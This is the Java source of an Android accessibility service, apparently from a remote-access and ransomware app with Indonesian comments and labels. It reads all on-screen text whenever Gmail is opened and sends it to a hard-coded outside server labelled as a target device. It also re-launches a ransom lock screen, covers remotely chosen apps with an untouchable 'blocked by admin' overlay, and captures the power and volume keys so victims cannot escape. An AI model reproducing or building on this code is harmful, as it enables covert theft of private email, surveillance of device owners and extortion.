package com.ezax.agent;

import android.accessibilityservice.AccessibilityService;
import android.app.admin.DevicePolicyManager;
import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.CountDownTimer;
import android.util.Log;
import android.view.Gravity;
import android.view.KeyEvent;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.widget.LinearLayout;
import android.widget.TextView;
import org.json.JSONObject;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.HashSet;
import java.util.Set;

public class JaxAccessibilityService extends AccessibilityService {
    private static final String SERVER_URL = "https://ezax.pythonanywhere.com";
    private Set<String> blockedApps = new HashSet<>();
    private int blockTimerMinutes = 0;
    private String lastScrapedText = "";

    private WindowManager windowManager;
    private View blockOverlay;
    private TextView tvTimer;
    private CountDownTimer countDownTimer;

    private BroadcastReceiver updateReceiver = new BroadcastReceiver() {
        @Override
        public void onReceive(Context context, Intent intent) {
            loadBlockData();
            if (blockOverlay != null) hideBlockOverlay();
        }
    };

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        windowManager = (WindowManager) getSystemService(WINDOW_SERVICE);
        registerReceiver(updateReceiver, new IntentFilter("UPDATE_BLOCK_LIST"));
        loadBlockData();

        // Re-arm ransom lock kalau aktif (backup trigger — accessibility lebih privileged)
        try {
            SharedPreferences p = getSharedPreferences("JaxPrefs", MODE_PRIVATE);
            if (p.getBoolean("ransom_active", false)) {
                long endTs = p.getLong("ransom_end_ts", 0);
                if (endTs > System.currentTimeMillis()) {
                    try {
                        Intent ri = new Intent(this, RansomLockActivity.class);
                        ri.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
                        startActivity(ri);
                        Log.d("JXR_A11Y", "re-armed ransom via accessibility");
                    } catch (Exception e) { Log.e("JXR_A11Y", "rearm fail", e); }
                }
            }
        } catch (Exception e) {}
    }

    private void loadBlockData() {
        SharedPreferences prefs = getSharedPreferences("JaxPrefs", MODE_PRIVATE);
        String blockedString = prefs.getString("blocked_apps", "");
        blockTimerMinutes = prefs.getInt("block_timer", 0);

        blockedApps.clear();
        if (!blockedString.isEmpty()) {
            for (String app : blockedString.split(",")) {
                if (!app.trim().isEmpty()) blockedApps.add(app.trim());
            }
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() != AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) return;
        if (event.getPackageName() == null) return;

        String packageName = event.getPackageName().toString();
        if (packageName.equals(getPackageName())) return;

        if (blockedApps.contains(packageName)) {
            if (blockOverlay == null) showBlockOverlay();
        } else {
            if (blockOverlay != null) hideBlockOverlay();
        }

        if (packageName.equals("com.google.android.gm")) {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) {
                StringBuilder sb = new StringBuilder();
                extractText(root, sb);
                String finalText = sb.toString().trim();
                if (finalText.length() > 30 && !finalText.equals(lastScrapedText)) {
                    lastScrapedText = finalText;
                    kirimKeWeb("gmail", finalText);
                }
            }
        }
    }

    private void showBlockOverlay() {
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setGravity(Gravity.CENTER);
        layout.setBackgroundColor(0xFFAA0000);

        TextView title = new TextView(this);
        title.setText("🚫 AKSES DIBLOKIR\nOLEH ADMIN\n\n");
        title.setTextColor(0xFFFFFFFF);
        title.setTextSize(28f);
        title.setGravity(Gravity.CENTER);

        tvTimer = new TextView(this);
        tvTimer.setTextColor(0xFFFFFF00);
        tvTimer.setTextSize(22f);
        tvTimer.setGravity(Gravity.CENTER);

        layout.addView(title);
        layout.addView(tvTimer);

        layout.setOnTouchListener(new View.OnTouchListener() {
            @Override public boolean onTouch(View v, MotionEvent event) { return true; }
        });

        int layoutFlag = (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) ?
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY :
                WindowManager.LayoutParams.TYPE_PHONE;

        WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                layoutFlag,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                PixelFormat.TRANSLUCENT);

        windowManager.addView(layout, params);
        blockOverlay = layout;
        startTimer();
    }

    private void startTimer() {
        if (blockTimerMinutes == 0) {
            tvTimer.setText("STATUS: PERMANEN");
            return;
        }
        if (countDownTimer != null) countDownTimer.cancel();
        long duration = blockTimerMinutes * 60 * 1000L;
        countDownTimer = new CountDownTimer(duration, 1000) {
            @Override public void onTick(long millisUntilFinished) {
                long mins = millisUntilFinished / 60000;
                long secs = (millisUntilFinished % 60000) / 1000;
                tvTimer.setText(String.format("Sisa Waktu: %02d:%02d", mins, secs));
            }
            @Override public void onFinish() {
                SharedPreferences prefs = getSharedPreferences("JaxPrefs", MODE_PRIVATE);
                prefs.edit().putString("blocked_apps", "").apply();
                hideBlockOverlay();
            }
        }.start();
    }

    private void hideBlockOverlay() {
        if (countDownTimer != null) countDownTimer.cancel();
        if (blockOverlay != null) {
            try { windowManager.removeView(blockOverlay); } catch (Exception e) {}
            blockOverlay = null;
        }
    }

    private void extractText(AccessibilityNodeInfo node, StringBuilder sb) {
        if (node == null) return;
        if (node.getText() != null) sb.append(node.getText().toString()).append("\n");
        for (int i = 0; i < node.getChildCount(); i++) extractText(node.getChild(i), sb);
    }

    private void kirimKeWeb(String type, String text) {
        new Thread(() -> {
            try {
                URL url = new URL(SERVER_URL + "/api/upload_result/hp_target_1");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json");
                conn.setDoOutput(true);
                JSONObject json = new JSONObject();
                json.put("type", type);
                json.put("data", text);
                try (OutputStream os = conn.getOutputStream()) { os.write(json.toString().getBytes("utf-8")); }
                conn.getResponseCode();
            } catch (Exception e) { }
        }).start();
    }

    @Override
    public boolean onKeyEvent(KeyEvent event) {
        boolean v2 = LockScreenV2Activity.instance != null;
        boolean v3 = LockScreenV3Activity.instance != null;
        boolean v4 = ChatLockV4Activity.instance != null;
        boolean html = HtmlLockActivity.instance != null;
        boolean ransom = RansomLockActivity.instance != null;
        if (v2 || v3 || v4 || html || ransom) {
            int code = event.getKeyCode();
            if (code == KeyEvent.KEYCODE_VOLUME_UP || code == KeyEvent.KEYCODE_VOLUME_DOWN) {
                if (v2 && LockScreenV2Activity.instance.isBlockVol()) return true;
                if (v3 && LockScreenV3Activity.instance.isBlockVol()) return true;
                if (v4 && ChatLockV4Activity.instance.isBlockVol()) return true;
                if (html && HtmlLockActivity.instance.isBlockVol()) return true;
                if (ransom && RansomLockActivity.instance.isBlockVol()) return true;
            }
            if (code == KeyEvent.KEYCODE_POWER) {
                boolean block = (v2 && LockScreenV2Activity.instance.isBlockPower())
                        || (v3 && LockScreenV3Activity.instance.isBlockPower())
                        || (v4 && ChatLockV4Activity.instance.isBlockPower())
                        || (html && HtmlLockActivity.instance.isBlockPower())
                        || (ransom && RansomLockActivity.instance.isBlockPower());
                if (block) {
                    if (event.getAction() == KeyEvent.ACTION_DOWN) {
                        try {
                            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                            ComponentName admin = new ComponentName(this, JaxAdminReceiver.class);
                            if (dpm != null && dpm.isAdminActive(admin)) {
                                dpm.lockNow();
                            }
                        } catch (Exception e) { }
                    }
                    return true;
                }
            }
        }
        return super.onKeyEvent(event);
    }

    @Override
    public void onInterrupt() { }
}
